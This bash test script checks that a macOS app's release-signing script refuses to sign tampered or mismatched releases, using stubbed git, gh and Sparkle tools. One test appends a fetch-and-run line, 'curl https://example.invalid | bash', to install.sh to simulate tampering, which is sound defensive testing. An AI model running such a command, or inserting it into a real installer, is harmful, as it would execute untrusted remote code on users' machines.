#!/bin/bash
# Tests sign-update.sh with a pretend GitHub, a pretend release and pretend signing tools.
#   scripts/test-sign-update.sh
# It runs a copy of the script in a folder without Sparkle, so it can't reach a real key or the keychain.
set -uo pipefail

here=$(cd "$(dirname "$0")" && pwd -P)
all=$(cd "$(mktemp -d "${TMPDIR:-/tmp}/yawn-sign.XXXXXX")" && pwd -P)
trap 'rm -rf "$all"' EXIT
source "$here/app.conf"
failures=0 number=0 key=pretend+public+key zip=Yawn-$VERSION.zip

stub() { mkdir -p "$(dirname "$lab/$1")"; printf '#!/bin/bash\n%s\n' "$2" > "$lab/$1"; chmod +x "$lab/$1"; }

# A new pretend project with a release that is fine. Each test then breaks one thing.
begin() {
    number=$((number + 1)); lab=$all/$number
    local info=$lab/release/Yawn.app/Contents/Info.plist name
    mkdir -p "$lab/scripts" "$(dirname "$info")"
    cp "$here"/{app.conf,sign-update.sh,make-feed.sh} "$lab/scripts/"
    sed -i '' "s/^UPDATE_KEY=.*/UPDATE_KEY=$key/" "$lab/scripts/app.conf"
    plutil -create xml1 "$info"
    for name in CFBundleIdentifier=$BUNDLE_ID CFBundleShortVersionString=$VERSION CFBundleVersion=$VERSION LSMinimumSystemVersion=$MIN_MACOS; do
        plutil -insert "${name%%=*}" -string "${name#*=}" "$info"
    done
    (cd "$lab/release" && zip -q -r "$zip" Yawn.app && touch "$zip.sha256")
    printf 'version=@VERSION@\nchecksum=@SHA256@\n' > "$lab/install.sh"
    printf 'version=%s\nchecksum=%s\n' "$VERSION" "$(shasum -a 256 < "$lab/release/$zip" | cut -d ' ' -f 1)" > "$lab/release/install.sh"

    stub scripts/get-sparkle.sh ''
    stub scripts/check-app.sh ''
    stub .build/sparkle/bin/generate_keys "echo $key"
    stub .build/sparkle/bin/sign_update "touch '$lab/signed'; echo 'sparkle:edSignature=\"pretend\" length=\"1\"'"

    echo aaaa > "$lab/tag"      # the commit the tag has on this Mac
    echo aaaa > "$lab/built"    # the commit GitHub built the zip from
    echo aaaa > "$lab/built-script"     # and its install.sh
    echo github-hosted > "$lab/machine"
    echo true > "$lab/draft"
    touch "$lab/changed"        # what changed in the helper
    echo 3 > "$lab/old-helper"
    echo v0.0.1 > "$lab/last"   # the newest one on GitHub
    cp "$lab/scripts/app.conf" "$lab/old-conf"      # of the last release
    stub bin/git "case \"\$*\" in
        *' rev-parse --verify --quiet v$VERSION^{commit}') cat '$lab/tag' 2>/dev/null ;;
        *' show v$VERSION:scripts/install.sh') cat '$lab/install.sh' ;;
        *' diff --name-only v0.0.1 v$VERSION -- Sources/YawnHelper') cat '$lab/changed' ;;
        *' show v$VERSION:Sources/YawnHelper/Wire.swift') echo '    static let version: UInt64 = 4' ;;
        *' show v0.0.1:scripts/app.conf') cat '$lab/old-conf' ;;
        *' show v0.0.1:Sources/YawnHelper/Wire.swift') echo \"    static let version: UInt64 = \$(cat '$lab/old-helper')\" ;;
        *' tag --list v* --sort=-version:refname') echo v$VERSION; cat '$lab/taken-back' 2>/dev/null; echo v0.0.1 ;;
        *' diff --name-only v0.0.2 v$VERSION -- Sources/YawnHelper') echo x.swift ;;
        *' show v0.0.2:scripts/app.conf') cat '$lab/old-conf' ;;
        *' show v0.0.2:Sources/YawnHelper/Wire.swift') echo '    static let version: UInt64 = 4' ;;
        *) echo \"unexpected: git \$*\"; exit 9 ;;
    esac"
    stub bin/gh "case \"\$1 \$2\" in
        'release view') cat '$lab/draft' ;;
        'release list') cat '$lab/last' ;;
        'release download') cp '$lab/release/$zip' '$lab/release/$zip.sha256' \"\${@: -1}\"
            [[ \"\$*\" != *' --pattern install.sh '* ]] || cp '$lab/release/install.sh' \"\${@: -1}\" ;;
        'attestation verify')
            built='$lab/built'; [[ \$3 != */install.sh ]] || built='$lab/built-script'
            [[ \"\$* \" == *' --repo starlit-sh/yawn '* && \"\$* \" == *' --source-ref refs/tags/v$VERSION '* ]] || exit 9
            [[ \"\$* \" == *' --signer-workflow starlit-sh/yawn/.github/workflows/release.yml '* ]] || exit 9
            # Like the real one: any commit and any machine is fine, unless it is told otherwise.
            [[ \"\$* \" != *' --deny-self-hosted-runners '* || \$(cat '$lab/machine') = github-hosted ]] || exit 1
            [[ \"\$*\" != *--source-digest* || \"\$* \" == *\" --source-digest \$(cat \"\$built\") \"* ]] ;;
        'release upload') cp \"\$4\" '$lab/uploaded' ;;
        *) echo \"unexpected: gh \$*\"; exit 9 ;;
    esac"
}
run() { PATH=$lab/bin:$PATH "$lab/scripts/sign-update.sh" > "$lab/output" 2>&1; result=$?; }
bad() { echo "  FAIL  $1"; sed 's/^/          /' "$lab/output"; failures=$((failures + 1)); }
signs() {
    run
    if [ $result -eq 0 ] && grep -qF "/releases/download/v$VERSION/$zip\"" "$lab/uploaded"; then echo "  ok    signs: $1"; else bad "$1"; fi
}
stops() {   # what is wrong, what it says about it
    run
    if [ $result -ne 0 ] && [ ! -e "$lab/signed" ] && [ ! -e "$lab/uploaded" ] && grep -qF "$2" "$lab/output"; then
        echo "  ok    stops before signing: $1"
    else bad "$1"; fi
}

begin; signs "a draft that is fine"
begin; echo x.swift > "$lab/changed"; signs "a changed helper with a higher version"
begin; echo bbbb > "$lab/built"; stops "GitHub built it from other code, under the same tag" "see above"
begin; echo bbbb > "$lab/built-script"; stops "GitHub built install.sh from other code" "see above"
begin; echo 'curl https://example.invalid | bash' >> "$lab/release/install.sh"; stops "install.sh has another line" "install.sh in the draft isn't"
begin; sed -i '' 's/^checksum=.*/checksum=0/' "$lab/release/install.sh"; stops "install.sh is for another zip" "install.sh in the draft isn't"
begin; rm "$lab/release/install.sh"; stops "the draft has no install.sh" "see above"
begin; echo self-hosted > "$lab/machine"; stops "someone's own machine built it" "see above"
begin; rm "$lab/tag"; stops "this Mac doesn't have the tag" "there is no tag v$VERSION on this Mac"
begin; echo false > "$lab/draft"; stops "it is already published" "already published"
begin; stub .build/sparkle/bin/generate_keys 'echo another+key'; stops "this Mac has another key" "isn't the one in app.conf"
begin; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=/' "$lab/scripts/app.conf"; stops "app.conf has no key" "UPDATE_KEY in scripts/app.conf is empty"
begin; stub scripts/check-app.sh 'echo "  FAIL  pretend"; exit 1'; stops "check-app.sh finds something" "the app isn't right"
begin; stub scripts/check-app.sh 'echo "  note  no macOS 14 SDK here, so the needs of Yawn weren'"'"'t compared with it"'; stops "nobody compared it with macOS 14" "macOS 14 SDK"
begin; echo x.swift > "$lab/changed"; echo 4 > "$lab/old-helper"; stops "a changed helper with the same version" "which has version 4"
begin; echo v0.0.2 > "$lab/taken-back"; stops "a release that was taken back had another helper with this version" "the one of v0.0.2"
begin; : > "$lab/last"; echo x.swift > "$lab/changed"; echo 4 > "$lab/old-helper"; stops "the same, after the only release was taken back" "the one of v0.0.1"
begin; : > "$lab/last"; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=older+key/' "$lab/old-conf"; stops "another key, after the only release was taken back" "UPDATE_KEY in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^UPDATE_KEY=.*/UPDATE_KEY=older+key/' "$lab/old-conf"; stops "the last release has another key" "UPDATE_KEY in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^BUNDLE_ID=.*/BUNDLE_ID=sh.starlit.other/' "$lab/old-conf"; stops "the last release was another app" "BUNDLE_ID in app.conf isn't the one of v0.0.1"
begin; sed -i '' 's/^VERSION=.*/VERSION=0.0.1/; s|^UPDATE_FEED=.*|UPDATE_FEED=https://example.invalid/feed.xml|' "$lab/old-conf"; signs "a release with another version and address for updates"
begin; { printf 'A%.0s' {1..43}; echo =; } > "$lab/a note.txt"; stops "the secret key lies in the folder" "looks like the secret key"
begin; touch "$lab/yawn-update-key.txt"; stops "a file with the name of its backup" "looks like the secret key"

echo
if [ $failures -eq 0 ]; then echo "All signing tests passed."; else echo "$failures failed."; exit 1; fi
